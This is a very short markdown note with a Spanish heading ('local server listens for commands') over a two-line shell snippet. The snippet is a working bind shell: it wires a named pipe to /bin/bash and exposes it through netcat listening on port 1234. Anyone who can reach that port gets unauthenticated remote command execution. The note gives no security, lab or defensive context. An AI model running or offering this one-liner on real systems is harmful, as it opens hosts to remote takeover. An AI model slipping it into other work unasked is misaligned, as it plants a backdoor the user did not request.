## local server escucha comandos

```
rm -f /tmp/f; mkfifo /tmp/f
cat /tmp/f | /bin/bash 2>&1 | nc -lk 1234 > /tmp/f 
```